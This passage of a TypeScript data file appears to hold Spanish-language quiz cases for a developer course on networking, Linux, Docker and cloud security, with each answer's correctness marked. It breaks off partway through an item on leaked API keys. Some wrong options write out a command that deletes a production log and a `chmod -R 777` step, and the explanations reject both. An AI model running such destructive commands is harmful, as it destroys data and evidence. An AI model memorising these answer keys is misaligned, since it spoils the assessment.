import { AppliedCaseSpec } from './appliedCaseTypes';

/**
 * 17 unique technical "Caso aplicado · Diagnóstico real" suites for Stage 4 Core:
 * - Module 4.2 Redes Web (6/6 lessons)
 * - Module 4.3 Sistemas Operativos y Docker (6/6 lessons)
 * - Module 4.4 Cloud y AppSec (5/5 lessons)
 */
export const APPLIED_CASES_STAGE_4_CORE: Record<string, AppliedCaseSpec> = {
  // === 4.2 Redes Web (6/6) ===
  'm42-l1-ip-redes-locales': {
    lessonId: 'm42-l1-ip-redes-locales',
    moduleCode: '4.2',
    badge: 'Redes · IP Privada vs Pública',
    scenarioTitle: 'Tu API corre en tu laptop, pero tu compañero en otra ciudad no puede abrir `192.168.1.15:3000`',
    scenarioContext:
      'Compartiste la URL `http://192.168.1.15:3000` por chat a un cliente externo. En tu casa abre al instante, pero desde otra ciudad siempre da timeout.',
    artifactLabel: 'Salida de ipconfig / ip addr',
    artifactCode: `eth0: inet 192.168.1.15/24 (RFC 1918 - red privada LAN)
Default gateway: 192.168.1.1`,
    stepA: {
      prompt: 'Paso A · ¿Por qué nadie fuera de tu Wi-Fi puede alcanzar `192.168.1.15`?',
      options: [
        {
          id: 'a1',
          label: 'Es una dirección IP privada (RFC 1918) válida únicamente dentro de tu red local; los routers de internet no la enrutan',
          isCorrect: true,
          explanation: 'Exacto: los rangos `192.168.x.x`, `10.x.x.x` y `172.16-31.x.x` solo existen detrás de tu router/NAT.',
        },
        {
          id: 'a2',
          label: 'El puerto 3000 está prohibido en todas las conexiones de internet',
          isCorrect: false,
          explanation: 'El puerto 3000 funciona perfecto en servidores públicos; el bloqueo es la IP privada.',
        },
        {
          id: 'a3',
          label: 'HTTP solo funciona entre computadoras del mismo fabricante',
          isCorrect: false,
          explanation: 'HTTP es independiente del hardware.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Cuál es la forma segura de mostrar tu app a un cliente externo?',
      options: [
        {
          id: 'b1',
          label: 'Desplegar en un servidor/PaaS con IP pública y HTTPS (o usar un túnel temporal controlado como Cloudflare Tunnel para demo)',
          isCorrect: true,
          explanation: 'Correcto: un despliegue público con HTTPS (o túnel cifrado temporal) expone el servicio sin abrir tu red doméstica.',
        },
        {
          id: 'b2',
          label: 'Mandarle `http://localhost:3000` en lugar de `192.168.1.15:3000`',
          isCorrect: false,
          explanation: '`localhost` apunta a la propia computadora del cliente, no a la tuya.',
        },
        {
          id: 'b3',
          label: 'Desactivar el firewall de tu laptop y reiniciar el navegador',
          isCorrect: false,
          explanation: 'Una IP privada sigue sin ser enrutable desde internet.',
        },
      ],
    },
  },

  'm42-l2-dns-agenda': {
    lessonId: 'm42-l2-dns-agenda',
    moduleCode: '4.2',
    badge: 'Redes · DNS y Registros',
    scenarioTitle: 'La web carga por IP pública, pero `api.miapp.com` falla con `NXDOMAIN`',
    scenarioContext:
      'Acabas de migrar tu servidor a una nueva IP `203.0.113.45`. Si entras directo a la IP responde, pero `curl https://api.miapp.com` devuelve `Could not resolve host`.',
    artifactLabel: 'Salida de nslookup / dig',
    artifactCode: `$ nslookup api.miapp.com
** server can't find api.miapp.com: NXDOMAIN`,
    stepA: {
      prompt: 'Paso A · ¿Qué indica exactamente el error `NXDOMAIN`?',
      options: [
        {
          id: 'a1',
          label: 'No existe un registro DNS (`A` / `AAAA` / `CNAME`) configurado para el subdominio `api.miapp.com`',
          isCorrect: true,
          explanation: 'Exacto: el servidor existe y responde por IP, pero la "agenda telefónica" DNS no tiene el subdominio `api`.',
        },
        {
          id: 'a2',
          label: 'PostgreSQL está caído dentro del servidor',
          isCorrect: false,
          explanation: 'La petición ni siquiera llegó al servidor porque falló la resolución DNS.',
        },
        {
          id: 'a3',
          label: 'El certificado TLS caducó ayer',
          isCorrect: false,
          explanation: 'El error TLS ocurre después de resolver el dominio y conectar por TCP.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué registro DNS debes crear en tu proveedor de dominio?',
      options: [
        {
          id: 'b1',
          label: 'Crear un registro `A` para el host `api` apuntando a `203.0.113.45` (con TTL bajo durante la migración) y verificar con `dig`',
          isCorrect: true,
          explanation: 'Correcto: el registro `A` traduce el nombre `api.miapp.com` a su dirección IPv4.',
        },
        {
          id: 'b2',
          label: 'Crear un registro `MX` apuntando al puerto 443',
          isCorrect: false,
          explanation: 'Los registros `MX` son para servidores de correo electrónico, no para tráfico web.',
        },
        {
          id: 'b3',
          label: 'Reiniciar el contenedor Docker de la base de datos',
          isCorrect: false,
          explanation: 'Reiniciar Docker no crea registros en tu zona DNS.',
        },
      ],
    },
  },

  'm42-l3-puertos-sockets': {
    lessonId: 'm42-l3-puertos-sockets',
    moduleCode: '4.2',
    badge: 'Redes · Puertos y Sockets',
    scenarioTitle: 'Tu backend falla al arrancar con `EADDRINUSE: address already in use :::3000`',
    scenarioContext:
      'Al levantar tu servidor Node/Python en local aparece `EADDRINUSE` en el puerto 3000 porque dejaste otra terminal abierta con una instancia anterior escuchando en el mismo puerto.',
    artifactLabel: 'Error al iniciar servidor',
    artifactCode: `Error: listen EADDRINUSE: address already in use :::3000
    at Server.setupListenHandle (node:net:1897:16)`,
    stepA: {
      prompt: 'Paso A · ¿Por qué el sistema operativo rechaza abrir el socket en el puerto 3000?',
      options: [
        {
          id: 'a1',
          label: 'Otro proceso ya está enlazado (LISTEN) al puerto TCP 3000 en la misma interfaz, y dos servidores no pueden compartirlo a la vez',
          isCorrect: true,
          explanation: 'Exacto: cada puerto TCP en una interfaz solo puede pertenecer a un socket en escucha simultáneamente.',
        },
        {
          id: 'a2',
          label: 'Te quedaste sin conexión a internet Wi-Fi',
          isCorrect: false,
          explanation: 'El enlace a `localhost:3000` es local y no requiere internet.',
        },
        {
          id: 'a3',
          label: 'El puerto 3000 solo se puede usar una vez al día',
          isCorrect: false,
          explanation: 'En cuanto detienes el proceso previo, el puerto queda libre al instante.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Cómo resuelves el conflicto limpiamente?',
      options: [
        {
          id: 'b1',
          label: 'Identificar qué PID ocupa el puerto 3000 (`lsof -i :3000` / `netstat -ano | findstr 3000`) y detener ese proceso (o usar otro `PORT=3001`)',
          isCorrect: true,
          explanation: 'Correcto: inspeccionar quién escucha en el puerto evita matar procesos a ciegas o reiniciar la PC.',
        },
        {
          id: 'b2',
          label: 'Borrar la carpeta `node_modules` y reinstalar todas las librerías',
          isCorrect: false,
          explanation: 'El proceso anterior seguiría corriendo y ocupando el puerto 3000.',
        },
        {
          id: 'b3',
          label: 'Cambiar el método HTTP de `GET` a `POST`',
          isCorrect: false,
          explanation: 'Los verbos HTTP son capa 7; el conflicto está en el puerto TCP (capa 4).',
        },
      ],
    },
  },

  'm42-l4-http-https-certificados': {
    lessonId: 'm42-l4-http-https-certificados',
    moduleCode: '4.2',
    badge: 'Seguridad Web · HTTPS / TLS',
    scenarioTitle: 'El navegador bloquea el login con `ERR_CERT_DATE_INVALID`',
    scenarioContext:
      'Los usuarios reportan pantalla roja de advertencia de seguridad al abrir tu tienda en producción. Al inspeccionar el certificado TLS ves que venció hace 2 horas.',
    artifactLabel: 'Inspección TLS (openssl)',
    artifactCode: `subject=CN=tienda.miapp.com
notAfter=Apr 01 00:00:00 2026 GMT  (EXPIRED)
issuer=Let's Encrypt R10`,
    stepA: {
      prompt: 'Paso A · ¿Por qué el navegador bloquea la página cuando el certificado expira?',
      options: [
        {
          id: 'a1',
          label: 'El handshake TLS rechaza certificados vencidos porque ya no puede garantizar la validez vigente de la identidad del servidor',
          isCorrect: true,
          explanation: 'Exacto: los certificados TLS tienen vigencia corta (ej. 90 días en Let\'s Encrypt) y requieren renovación automática.',
        },
        {
          id: 'a2',
          label: 'El HTML de la página tiene una etiqueta `<div>` sin cerrar',
          isCorrect: false,
          explanation: 'El navegador ni siquiera descarga el HTML si falla la validación TLS.',
        },
        {
          id: 'a3',
          label: 'El servidor de base de datos se quedó sin espacio',
          isCorrect: false,
          explanation: '`ERR_CERT_DATE_INVALID` proviene exclusivamente del certificado TLS.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué acción corrige el incidente y evita que vuelva a vencer?',
      options: [
        {
          id: 'b1',
          label: 'Renovar el certificado TLS (ej. `certbot renew` o renovación automática en Caddy/Cloudflare), recargar el proxy inverso y configurar alerta 15 días antes del vencimiento',
          isCorrect: true,
          explanation: 'Correcto: automatizar la renovación + monitoreo preventivo elimina caídas por certificados vencidos.',
        },
        {
          id: 'b2',
          label: 'Redirigir todo el sitio a `http://` sin cifrado para quitar el aviso rojo',
          isCorrect: false,
          explanation: 'Expondrías contraseñas y sesiones de clientes en texto plano por la red.',
        },
        {
          id: 'b3',
          label: 'Pedir a los clientes que retrasen el reloj de su computadora',
          isCorrect: false,
          explanation: 'Jamás es una solución válida ni segura en producción.',
        },
      ],
    },
  },

  'm42-l5-cors-explicado-facil': {
    lessonId: 'm42-l5-cors-explicado-facil',
    moduleCode: '4.2',
    badge: 'Seguridad Navegador · CORS',
    scenarioTitle: 'Tu API responde `200 OK` en Postman, pero el frontend falla por CORS',
    scenarioContext:
      'Tu frontend en `https://app.miweb.com` llama a `https://api.miweb.com/pedidos` enviando cookies de sesión (`credentials: "include"`). En Postman funciona, pero Chrome bloquea la respuesta.',
    artifactLabel: 'Consola de Chrome DevTools',
    artifactCode: `Access to fetch at 'https://api.miweb.com/pedidos' from origin 'https://app.miweb.com'
has been blocked by CORS policy: The value of 'Access-Control-Allow-Origin' header
must not be the wildcard '*' when the request's credentials mode is 'include'.`,
    stepA: {
      prompt: 'Paso A · ¿Por qué funciona en Postman pero falla en Chrome?',
      options: [
        {
          id: 'a1',
          label: 'CORS es una protección del navegador: prohíbe usar `Access-Control-Allow-Origin: *` cuando se envían credenciales/cookies',
          isCorrect: true,
          explanation: 'Exacto: Postman no aplica CORS; el navegador exige que el backend liste el origen exacto cuando hay `credentials: include`.',
        },
        {
          id: 'a2',
          label: 'Chrome no soporta peticiones `fetch` hacia subdominios `api.`',
          isCorrect: false,
          explanation: 'Sí las soporta siempre que el servidor autorice el origen correcto en los encabezados CORS.',
        },
        {
          id: 'a3',
          label: 'El frontend debe instalar un plugin de Postman para funcionar',
          isCorrect: false,
          explanation: 'CORS se configura en los encabezados HTTP del servidor backend.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué configuración exacta en el backend resuelve CORS de forma segura?',
      options: [
        {
          id: 'b1',
          label: 'Configurar `Access-Control-Allow-Origin: https://app.miweb.com` (origen explícito en lista blanca) junto con `Access-Control-Allow-Credentials: true`',
          isCorrect: true,
          explanation: 'Correcto: autorizas únicamente tu dominio real y permites el envío seguro de cookies.',
        },
        {
          id: 'b2',
          label: 'Dejar `Access-Control-Allow-Origin: *` y decirle a los usuarios que desactiven la seguridad de Chrome',
          isCorrect: false,
          explanation: 'Es inseguro y ningún usuario real desactivará las protecciones de su navegador.',
        },
        {
          id: 'b3',
          label: 'Reflejar ciegamente cualquier encabezado `Origin` que llegue sin lista blanca',
          isCorrect: false,
          explanation: 'Reflejar cualquier origen con `Allow-Credentials: true` abre una vulnerabilidad crítica de robo de datos.',
        },
      ],
    },
  },

  'm42-l6-diagnostico-red': {
    lessonId: 'm42-l6-diagnostico-red',
    moduleCode: '4.2',
    badge: 'Diagnóstico · ping, traceroute, curl',
    scenarioTitle: '`ping` responde en 12 ms, pero `curl -I https://api.ejemplo.com` da `Connection refused`',
    scenarioContext:
      'El servidor remoto está encendido y responde al ICMP `ping`, pero los clientes reciben `Connection refused` al intentar conectar al puerto 443.',
    artifactLabel: 'Pruebas desde terminal',
    artifactCode: `$ ping -c 2 api.ejemplo.com   -> 64 bytes: time=12.4 ms (0% loss)
$ curl -Iv https://api.ejemplo.com -> connect to 198.51.100.10 port 443 failed: Connection refused`,
    stepA: {
      prompt: 'Paso A · ¿Qué descarta el `ping` exitoso y qué señala `Connection refused`?',
      options: [
        {
          id: 'a1',
          label: 'La red y el DNS funcionan, pero ningún servicio (Nginx/API) está escuchando en el puerto 443 del servidor destino (o el firewall lo rechaza activamente)',
          isCorrect: true,
          explanation: 'Exacto: `ping` confirma conectividad IP y DNS; `Connection refused` indica TCP RST porque el proceso en 443 está caído o bloqueado.',
        },
        {
          id: 'a2',
          label: 'El dominio `api.ejemplo.com` no existe en DNS',
          isCorrect: false,
          explanation: 'Ambos comandos resolvieron `198.51.100.10` correctamente.',
        },
        {
          id: 'a3',
          label: 'El cable de red del cliente está desconectado',
          isCorrect: false,
          explanation: 'Con el cable desconectado el `ping` fallaría al 100%.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Cuál es el siguiente paso diagnóstico dentro del servidor?',
      options: [
        {
          id: 'b1',
          label: 'Verificar si el proxy/servidor web está corriendo y escuchando en 443 (`systemctl status nginx` y `ss -tulpn | grep 443`) y revisar sus logs',
          isCorrect: true,
          explanation: 'Correcto: confirma en segundos si el servicio se detuvo por error de configuración o crash.',
        },
        {
          id: 'b2',
          label: 'Cambiar el DNS a otro proveedor',
          isCorrect: false,
          explanation: 'El DNS ya resolvió la IP correcta.',
        },
        {
          id: 'b3',
          label: 'Ejecutar `ping` 100 veces más hasta que abra el puerto 443',
          isCorrect: false,
          explanation: 'Hacer ping nunca levanta un proceso detenido.',
        },
      ],
    },
  },

  // === 4.3 Sistemas Operativos y Docker (6/6) ===
  'm43-l1-procesos-ram-permisos': {
    lessonId: 'm43-l1-procesos-ram-permisos',
    moduleCode: '4.3',
    badge: 'Linux / SO · Procesos y OOM',
    scenarioTitle: 'Tu worker de Python muere repentinamente con código de salida `137` (`Killed`)',
    scenarioContext:
      'Al procesar un archivo CSV de 2 GB cargándolo entero en una lista en memoria dentro de un servidor con 1 GB de RAM, el proceso se detiene sin mostrar traceback de Python.',
    artifactLabel: 'Salida de dmesg / terminal',
    artifactCode: `$ python worker.py
Killed (exit code 137)
dmesg: Out of memory: Killed process 4812 (python) total-vm:1420MB`,
    stepA: {
      prompt: 'Paso A · ¿Por qué el proceso terminó con código `137` sin lanzar excepción de Python?',
      options: [
        {
          id: 'a1',
          label: 'El OOM Killer del kernel Linux mató el proceso con `SIGKILL` (128 + 9 = 137) al exceder la RAM disponible',
          isCorrect: true,
          explanation: 'Exacto: `SIGKILL` termina el proceso desde el sistema operativo de inmediato sin dejar que Python capture la señal.',
        },
        {
          id: 'a2',
          label: 'Había un error de sintaxis en la línea 137 del archivo',
          isCorrect: false,
          explanation: 'Un error de sintaxis imprime `SyntaxError` y devuelve código 1, no `Killed (137)`.',
        },
        {
          id: 'a3',
          label: 'El archivo CSV tenía permisos de solo lectura',
          isCorrect: false,
          explanation: 'Permisos insuficientes lanzan `PermissionError`, no `Out of memory`.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Cómo corriges el problema de raíz en el programa?',
      options: [
        {
          id: 'b1',
          label: 'Procesar el CSV por lotes/streaming línea a línea (`for row in csv.reader(f)`) en lugar de cargarlo entero en RAM, y fijar límites de memoria observables',
          isCorrect: true,
          explanation: 'Correcto: leer en streaming usa memoria constante O(1) sin importar si el archivo pesa 2 GB o 20 GB.',
        },
        {
          id: 'b2',
          label: 'Envolver todo el script en `try: ... except Exception: pass`',
          isCorrect: false,
          explanation: '`SIGKILL` del OOM Killer nunca puede ser atrapado por `try/except`.',
        },
        {
          id: 'b3',
          label: 'Cambiar los permisos del archivo a `chmod 777`',
          isCorrect: false,
          explanation: 'Los permisos del archivo no reducen el consumo de RAM.',
        },
      ],
    },
  },

  'm43-l2-bash-linux': {
    lessonId: 'm43-l2-bash-linux',
    moduleCode: '4.3',
    badge: 'Bash / Linux · Tuberías y Logs',
    scenarioTitle: 'Necesitas encontrar los últimos 20 errores `500` en un log de 4 millones de líneas',
    scenarioContext:
      'El archivo `/var/log/api/app.log` pesa 1.8 GB en el servidor de producción. Abrir el archivo completo en un editor colgaría la sesión SSH.',
    artifactLabel: 'Estructura del log',
    artifactCode: `2026-04-02T14:01:02Z INFO  GET /health 200
2026-04-02T14:01:05Z ERROR POST /checkout 500 timeout db`,
    stepA: {
      prompt: 'Paso A · ¿Por qué usar tuberías (`|`) en Bash es la herramienta adecuada aquí?',
      options: [
        {
          id: 'a1',
          label: 'Permite filtrar y recortar el archivo en streaming sin cargar los 1.8 GB completos en memoria',
          isCorrect: true,
          explanation: 'Exacto: las utilidades POSIX (`grep`, `tail`, `awk`) procesan línea por línea con mínimo uso de RAM.',
        },
        {
          id: 'a2',
          label: 'Porque Linux no permite leer archivos mayores a 10 MB',
          isCorrect: false,
          explanation: 'Linux lee archivos de terabytes; el límite práctico es cargarlos enteros en un editor interactivo.',
        },
        {
          id: 'a3',
          label: 'Porque `grep` borra automáticamente los errores del servidor',
          isCorrect: false,
          explanation: '`grep` solo lee y filtra texto, no modifica el archivo.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué comando exacto te muestra los últimos 20 errores `500`?',
      options: [
        {
          id: 'b1',
          label: '`grep " 500 " /var/log/api/app.log | tail -n 20`',
          isCorrect: true,
          explanation: 'Correcto: filtra las líneas con estado 500 y se queda únicamente con las 20 más recientes.',
        },
        {
          id: 'b2',
          label: '`rm -f /var/log/api/app.log | head -n 20`',
          isCorrect: false,
          explanation: 'Eso borraría el archivo de logs destruyendo toda la evidencia del incidente.',
        },
        {
          id: 'b3',
          label: '`cat /var/log/api/app.log`',
          isCorrect: false,
          explanation: 'Imprimiría 4 millones de líneas saturando tu terminal SSH.',
        },
      ],
    },
  },

  'm43-l3-powershell-cmd': {
    lessonId: 'm43-l3-powershell-cmd',
    moduleCode: '4.3',
    badge: 'Windows · PowerShell',
    scenarioTitle: 'Script de automatización en Windows falla al usar sintaxis Bash (`&&` y `export`)',
    scenarioContext:
      'En Windows PowerShell 5.1 ejecutaste `export NODE_ENV=production && npm run build` y el comando falló con error de sintaxis antes de compilar.',
    artifactLabel: 'Error en PowerShell 5.1',
    artifactCode: `El token '&&' no es un separador de instrucciones válido en esta versión.
export : El término 'export' no se reconoce como nombre de un cmdlet`,
    stepA: {
      prompt: 'Paso A · ¿Por qué fallaron `export` y `&&` en Windows PowerShell 5.1?',
      options: [
        {
          id: 'a1',
          label: 'PowerShell 5.1 usa `$env:VAR` para variables de entorno y `;` + `$LASTEXITCODE` (no sintaxis POSIX Bash)',
          isCorrect: true,
          explanation: 'Exacto: en equipos mixtos Windows/Linux es clave conocer la sintaxis nativa de PowerShell o usar scripts cross-platform.',
        },
        {
          id: 'a2',
          label: 'Node.js no puede compilar proyectos en Windows',
          isCorrect: false,
          explanation: 'Node.js funciona nativamente en Windows; el error era del shell.',
        },
        {
          id: 'a3',
          label: 'Faltó ejecutar el comando con permisos de BIOS',
          isCorrect: false,
          explanation: 'Es un tema de sintaxis del intérprete PowerShell, no de permisos.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué instrucción equivalente funciona en Windows PowerShell 5.1?',
      options: [
        {
          id: 'b1',
          label: '`$env:NODE_ENV="production"; npm run build` (y en proyectos compartidos, usar `cross-env` en `package.json`)',
          isCorrect: true,
          explanation: 'Correcto: `$env:` define la variable en PowerShell y `cross-env` garantiza compatibilidad entre Windows, macOS y Linux.',
        },
        {
          id: 'b2',
          label: '`sudo export NODE_ENV=production && npm run build`',
          isCorrect: false,
          explanation: 'Ni `sudo` ni `export` ni `&&` existen de forma nativa en PowerShell 5.1.',
        },
        {
          id: 'b3',
          label: 'Editar manualmente `C:\\Windows\\System32`',
          isCorrect: false,
          explanation: 'Nunca debes modificar archivos de `System32` para variables de entorno de un proyecto.',
        },
      ],
    },
  },

  'm43-l4-que-es-docker': {
    lessonId: 'm43-l4-que-es-docker',
    moduleCode: '4.3',
    badge: 'Docker · Persistencia y Volúmenes',
    scenarioTitle: 'Todos los datos de PostgreSQL en Docker desaparecieron al recrear el contenedor',
    scenarioContext:
      'Levantaste PostgreSQL con `docker run -d --name pg postgres:16`. Tras actualizar la imagen y recrear el contenedor, todas las tablas creadas durante la semana desaparecieron.',
    artifactLabel: 'Comando original ejecutado',
    artifactCode: `docker run -d --name pg -e POSTGRES_PASSWORD=dev postgres:16
# Sin bandera -v (volumen persistente)`,
    stepA: {
      prompt: 'Paso A · ¿Por qué se borraron los datos al reemplazar el contenedor?',
      options: [
        {
          id: 'a1',
          label: 'El sistema de archivos interno de un contenedor Docker es efímero: al destruir el contenedor se pierde todo lo que no esté en un volumen',
          isCorrect: true,
          explanation: 'Exacto: los contenedores están diseñados para ser desechables; el estado persistente debe vivir en un volumen externo.',
        },
        {
          id: 'a2',
          label: 'PostgreSQL borra sus tablas automáticamente cada 7 días',
          isCorrect: false,
          explanation: 'PostgreSQL persiste los datos en `/var/lib/postgresql/data`, pero esa capa efímera se destruyó con el contenedor.',
        },
        {
          id: 'a3',
          label: 'Faltó pasar la bandera `-p 80:80`',
          isCorrect: false,
          explanation: '`-p` publica puertos de red, no persiste datos en disco.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Cómo aseguras la persistencia al levantar el contenedor?',
      options: [
        {
          id: 'b1',
          label: 'Montar un volumen nombrado: `docker run -d -v pgdata:/var/lib/postgresql/data ... postgres:16`',
          isCorrect: true,
          explanation: 'Correcto: el volumen `pgdata` sobrevive a reinicios y actualizaciones de la imagen del contenedor.',
        },
        {
          id: 'b2',
          label: 'No actualizar ni reiniciar jamás el contenedor',
          isCorrect: false,
          explanation: 'Cualquier reinicio del servidor o parche de seguridad te obligará a recrearlo.',
        },
        {
          id: 'b3',
          label: 'Guardar la contraseña en el nombre del contenedor',
          isCorrect: false,
          explanation: 'No tiene relación con la persistencia y además expone secretos.',
        },
      ],
    },
  },

  'm43-l5-dockerfile-compose': {
    lessonId: 'm43-l5-dockerfile-compose',
    moduleCode: '4.3',
    badge: 'Dockerfile · Caché de Capas y Seguridad',
    scenarioTitle: 'Cada cambio de 1 línea en `src/` tarda 4 minutos reinstalando `npm install` y corre como `root`',
    scenarioContext:
      'El `Dockerfile` copia todo el proyecto antes de instalar dependencias y no define un usuario no-root.',
    artifactLabel: 'Dockerfile actual',
    artifactCode: `FROM node:20
WORKDIR /app
COPY . .
RUN npm install
CMD ["node", "server.js"]`,
    stepA: {
      prompt: 'Paso A · ¿Por qué `docker build` reinstala `npm install` en cada pequeño cambio de código?',
      options: [
        {
          id: 'a1',
          label: '`COPY . .` antes de `RUN npm install` invalida la caché de Docker cada vez que cambia cualquier archivo en `src/`',
          isCorrect: true,
          explanation: 'Exacto: Docker invalida todas las capas posteriores a la primera capa que cambió.',
        },
        {
          id: 'a2',
          label: 'Docker no soporta caché en imágenes de Node.js',
          isCorrect: false,
          explanation: 'Docker cachea cualquier capa cuyas entradas no hayan cambiado.',
        },
        {
          id: 'a3',
          label: '`WORKDIR /app` borra la carpeta en cada build',
          isCorrect: false,
          explanation: '`WORKDIR` solo establece el directorio de trabajo.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué mejora resuelve velocidad de build y seguridad en producción?',
      options: [
        {
          id: 'b1',
          label: 'Copiar primero `package*.json`, correr `npm ci --omit=dev`, luego `COPY . .`, usar imagen `node:20-alpine` y ejecutar con `USER node`',
          isCorrect: true,
          explanation: 'Correcto: aprovecha caché de capas, reduce tamaño de imagen y evita correr como `root`.',
        },
        {
          id: 'b2',
          label: 'Poner `RUN npm install` dentro del comando `CMD` cada vez que arranca el contenedor',
          isCorrect: false,
          explanation: 'Haría lentísimo cada arranque y requeriría internet en producción para iniciar.',
        },
        {
          id: 'b3',
          label: 'Añadir `RUN chmod -R 777 /app` al final',
          isCorrect: false,
          explanation: 'Empeora la seguridad y no acelera el build.',
        },
      ],
    },
  },

  'm43-l6-proxies-inversos-https': {
    lessonId: 'm43-l6-proxies-inversos-https',
    moduleCode: '4.3',
    badge: 'Nginx / Proxy Inverso · IP Real y Rate Limit',
    scenarioTitle: 'Tu Rate Limiter bloqueó a TODOS los usuarios a la vez detrás de Nginx',
    scenarioContext:
      'Desplegaste tu API detrás de un proxy inverso Nginx en la misma máquina. En cuanto llegó tráfico normal, el Rate Limiter bloqueó a todos los clientes porque todos parecían venir de `127.0.0.1`.',
    artifactLabel: 'Logs de la API detrás de Nginx',
    artifactCode: `req.ip = 127.0.0.1 -> GET /api/catalog (Usuario A)
req.ip = 127.0.0.1 -> GET /api/catalog (Usuario B)
429 Too Many Requests para 127.0.0.1`,
    stepA: {
      prompt: 'Paso A · ¿Por qué la API ve a todos los usuarios con IP `127.0.0.1`?',
      options: [
        {
          id: 'a1',
          label: 'La conexión TCP directa hacia la API proviene del proxy local (Nginx), y falta reenviar/confiar en `X-Forwarded-For` (`trust proxy`)',
          isCorrect: true,
          explanation: 'Exacto: Nginx termina la conexión externa y abre una nueva hacia `127.0.0.1:3000`; sin headers reenviados, la API solo ve al proxy.',
        },
        {
          id: 'a2',
          label: 'Todos tus usuarios viven en la misma casa',
          isCorrect: false,
          explanation: '`127.0.0.1` es loopback local del servidor donde corre Nginx.',
        },
        {
          id: 'a3',
          label: 'HTTPS oculta las direcciones IP a propósito',
          isCorrect: false,
          explanation: 'HTTPS cifra el contenido, no convierte las IPs en `127.0.0.1`.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué configuración exacta corrige esto?',
      options: [
        {
          id: 'b1',
          label: 'Enviar `proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;` en Nginx y activar `app.set("trust proxy", 1)` en el backend',
          isCorrect: true,
          explanation: 'Correcto: la API identifica la IP real de cada cliente confiando solo en el salto de tu proxy inverso.',
        },
        {
          id: 'b2',
          label: 'Desactivar el Rate Limiter por completo en producción',
          isCorrect: false,
          explanation: 'Dejaría tu API indefensa frente a ataques de fuerza bruta y bots.',
        },
        {
          id: 'b3',
          label: 'Quitar Nginx y exponer el puerto 3000 en HTTP sin TLS',
          isCorrect: false,
          explanation: 'Perderías TLS, balanceo y aislamiento de tu servidor de aplicaciones.',
        },
      ],
    },
  },

  // === 4.4 Cloud y AppSec (5/5) ===
  'm44-l1-nube-iaas-paas-saas': {
    lessonId: 'm44-l1-nube-iaas-paas-saas',
    moduleCode: '4.4',
    badge: 'Cloud · IaaS vs PaaS vs SaaS',
    scenarioTitle: 'Equipo pequeño gasta 15 horas/semana parcheando Linux y firewalls manuales',
    scenarioContext:
      'Dos desarrolladores rentaron 3 servidores Linux vacíos (IaaS) para correr una API estándar y PostgreSQL. Cada semana pierden horas actualizando kernels, backups manuales y certificados.',
    artifactLabel: 'Distribución de tiempo semanal (equipo de 2)',
    artifactCode: `Desarrollo de producto: 45%
Mantenimiento OS/parches/backups manuales: 55%`,
    stepA: {
      prompt: 'Paso A · ¿Qué desajuste de modelo de nube está frenando al equipo?',
      options: [
        {
          id: 'a1',
          label: 'Están asumiendo gestión manual de IaaS cuando un PaaS + BD gestionada cubriría el 100% de sus necesidades con mucho menos mantenimiento',
          isCorrect: true,
          explanation: 'Exacto: en IaaS administras SO, parches y red; en PaaS te enfocas en tu código y datos.',
        },
        {
          id: 'a2',
          label: 'Linux no sirve para ejecutar APIs en la nube',
          isCorrect: false,
          explanation: 'Linux corre casi toda la nube; el punto es quién administra el SO (tú en IaaS vs el proveedor en PaaS).',
        },
        {
          id: 'a3',
          label: 'Deberían comprar servidores físicos y ponerlos en su oficina',
          isCorrect: false,
          explanation: 'Añadiría aún más mantenimiento físico, electricidad y red.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué decisión cloud optimiza el foco del equipo?',
      options: [
        {
          id: 'b1',
          label: 'Migrar la API a un PaaS (deploy desde Git + TLS automático) y usar PostgreSQL gestionado con backups automáticos',
          isCorrect: true,
          explanation: 'Correcto: reduce la carga operativa y devuelve el tiempo del equipo al producto.',
        },
        {
          id: 'b2',
          label: 'Dejar de instalar actualizaciones de seguridad en los servidores Linux',
          isCorrect: false,
          explanation: 'Servidores sin parches en internet son comprometidos rápidamente.',
        },
        {
          id: 'b3',
          label: 'Contratar 4 servidores IaaS adicionales',
          isCorrect: false,
          explanation: 'Multiplicaría aún más las horas de administración manual.',
        },
      ],
    },
  },

  'm44-l2-variables-entorno-claves': {
    lessonId: 'm44-l2-variables-entorno-claves',
    moduleCode: '4.4',
    badge: 'AppSec · Gestión de Secretos',
    scenarioTitle: 'Factura inesperada de $1,800 en 4 horas tras subir `API_KEY` a un repo público',
    scenarioContext:
      'Alguien pegó una llave de API de pago en `src/config.ts`, hizo push a GitHub y luego la borró en el siguiente commit. Aun así, un bot la usó durante horas.',
    artifactLabel: 'Historial de Git',
    artifactCode: `commit 8a1f2d: "quitar api key"
commit 3c9b11: "agregar integracion" -> const API_KEY = "sk-live-9482..."`,
    stepA: {
      prompt: 'Paso A · ¿Por qué el atacante pudo seguir usando la llave después de borrarla en el segundo commit?',
      options: [
        {
          id: 'a1',
          label: 'Los bots escanean commits públicos en segundos y el secreto sigue viviendo en el commit anterior del historial de Git',
          isCorrect: true,
          explanation: 'Exacto: borrar una línea en un commit nuevo no invalida una clave ya expuesta.',
        },
        {
          id: 'a2',
          label: 'GitHub envía las claves por correo a otros usuarios',
          isCorrect: false,
          explanation: 'Son bots automatizados leyendo el stream público de eventos de Git.',
        },
        {
          id: 'a3',
          label: 'TypeScript guarda las constantes en el navegador del cliente para siempre',
          isCorrect: false,
          explanation: 'El robo ocurrió por el commit público en Git.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué acción inmediata es obligatoria ante una llave filtrada?',
      options: [
        {
          id: 'b1',
          label: 'Revocar y rotar la llave inmediatamente en el proveedor, mover la nueva a variables de entorno (`.env` en `.gitignore`) y poner límites de gasto',
          isCorrect: true,
          explanation: 'Correcto: toda credencial que tocó un repo público debe considerarse comprometida y rotarse al instante.',
        },
        {
